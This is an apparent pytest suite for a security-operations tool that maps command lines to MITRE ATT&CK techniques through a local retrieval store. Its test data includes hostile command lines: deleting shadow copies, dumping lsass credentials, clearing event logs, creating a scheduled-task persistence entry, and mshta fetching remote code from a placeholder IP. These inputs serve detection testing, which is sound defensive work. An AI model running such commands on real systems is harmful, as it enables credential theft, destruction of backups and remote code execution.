"""Phase 5 tests: ATT&CK knowledge base and local RAG store."""
from __future__ import annotations

import json
from pathlib import Path

import pytest

from soc.dataset_generator import generate_benchmark
from soc.mitre_kb import Technique, load_stix, seed_techniques
from soc.rag_store import HashEmbedder, RagStore, get_embedder
from soc.triage_agent import build_query

RECORDS, MANIFEST = generate_benchmark(42)
ENTS = MANIFEST.by_id()


@pytest.fixture()
def store(tmp_path: Path) -> RagStore:
    return RagStore(persist_dir=tmp_path / "chroma", backend="hash")


def test_kb_ids_unique_and_cover_every_benchmark_technique() -> None:
    kb = seed_techniques()
    ids = [t.id for t in kb]
    assert len(ids) == len(set(ids))
    assert {e.mitre_id for e in MANIFEST.entries if e.mitre_id} <= set(ids)
    assert len(kb) >= 40  # distractors present, so retrieval must discriminate


def test_hash_embedder_deterministic_and_normalized() -> None:
    a, b = HashEmbedder().embed(["vssadmin delete shadows"]), HashEmbedder().embed(["vssadmin delete shadows"])
    assert a == b and len(a[0]) == 384
    assert abs(sum(x * x for x in a[0]) - 1.0) < 1e-6


def test_index_persists_and_is_not_rebuilt(tmp_path: Path) -> None:
    first = RagStore(persist_dir=tmp_path / "c", backend="hash")
    assert first.built_now and first._col.count() == len(first.techniques)
    second = RagStore(persist_dir=tmp_path / "c", backend="hash")
    assert not second.built_now and second._col.count() == len(first.techniques)


def test_stale_index_is_replaced_when_kb_changes(tmp_path: Path) -> None:
    RagStore(persist_dir=tmp_path / "c", backend="hash")
    small = RagStore(persist_dir=tmp_path / "c", backend="hash", techniques=seed_techniques()[:5])
    assert small.built_now and small._col.count() == 5
    names = [c if isinstance(c, str) else c.name for c in small._client.list_collections()]
    assert len([n for n in names if n.startswith("mitre_")]) == 1


@pytest.mark.parametrize("text,expected", [
    ("vssadmin.exe delete shadows /all /quiet", "T1490"),
    ("procdump64.exe -accepteula -ma lsass.exe C:\\Windows\\Temp\\a.dmp", "T1003.001"),
    ("wevtutil.exe cl Security", "T1070.001"),
    ("schtasks.exe /Create /SC ONLOGON /TN Upd /TR evil.ps1", "T1053.005"),
    ("mshta.exe http://203.0.113.5/a.hta", "T1218.005"),
])
def test_known_commands_retrieve_expected_technique_first(store: RagStore, text: str, expected: str) -> None:
    assert store.query(text, 4)[0].id == expected


def test_retrieval_recall_regression_guard(store: RagStore) -> None:
    attacks = [(r, ENTS[r.record_id]) for r in RECORDS if ENTS[r.record_id].mitre_id]
    hits = sum(e.mitre_id in [c.id for c in store.query(build_query(r), 4)] for r, e in attacks)
    assert hits / len(attacks) >= 0.90, hits / len(attacks)


def test_query_modes_and_k(store: RagStore) -> None:
    for mode in ("hybrid", "vector", "lexical"):
        out = store.query("rundll32.exe javascript mshtml", 3, mode)  # type: ignore[arg-type]
        assert len(out) == 3 and out == sorted(out, key=lambda c: -c.score)


def test_onnx_failure_falls_back_visibly(monkeypatch: pytest.MonkeyPatch) -> None:
    import soc.rag_store as rs

    class Boom:
        def __init__(self) -> None:
            raise RuntimeError("model not cached")

    monkeypatch.setattr(rs, "OnnxMiniLMEmbedder", Boom)
    emb, note = get_embedder("onnx_minilm")
    assert emb.name == "hash" and "FALLBACK" in note


def test_stix_loader_parses_bundle(tmp_path: Path) -> None:
    bundle = {"objects": [
        {"type": "attack-pattern", "name": "PowerShell", "description": "Abuse   PowerShell.",
         "external_references": [{"source_name": "mitre-attack", "external_id": "T1059.001"}],
         "kill_chain_phases": [{"phase_name": "execution"}], "x_mitre_platforms": ["Windows"]},
        {"type": "attack-pattern", "name": "Command and Scripting Interpreter", "description": "x",
         "external_references": [{"source_name": "mitre-attack", "external_id": "T1059"}],
         "kill_chain_phases": [{"phase_name": "execution"}]},
        {"type": "attack-pattern", "name": "Old", "x_mitre_deprecated": True,
         "external_references": [{"source_name": "mitre-attack", "external_id": "T1000"}]},
        {"type": "malware", "name": "ignored"}]}
    p = tmp_path / "enterprise-attack.json"
    p.write_text(json.dumps(bundle), encoding="utf-8")
    techs = load_stix(p)
    assert {t.id for t in techs} == {"T1059.001", "T1059"}
    sub = next(t for t in techs if t.id == "T1059.001")
    assert sub.name == "Command and Scripting Interpreter: PowerShell" and sub.tactic == "Execution"
    assert isinstance(sub, Technique)
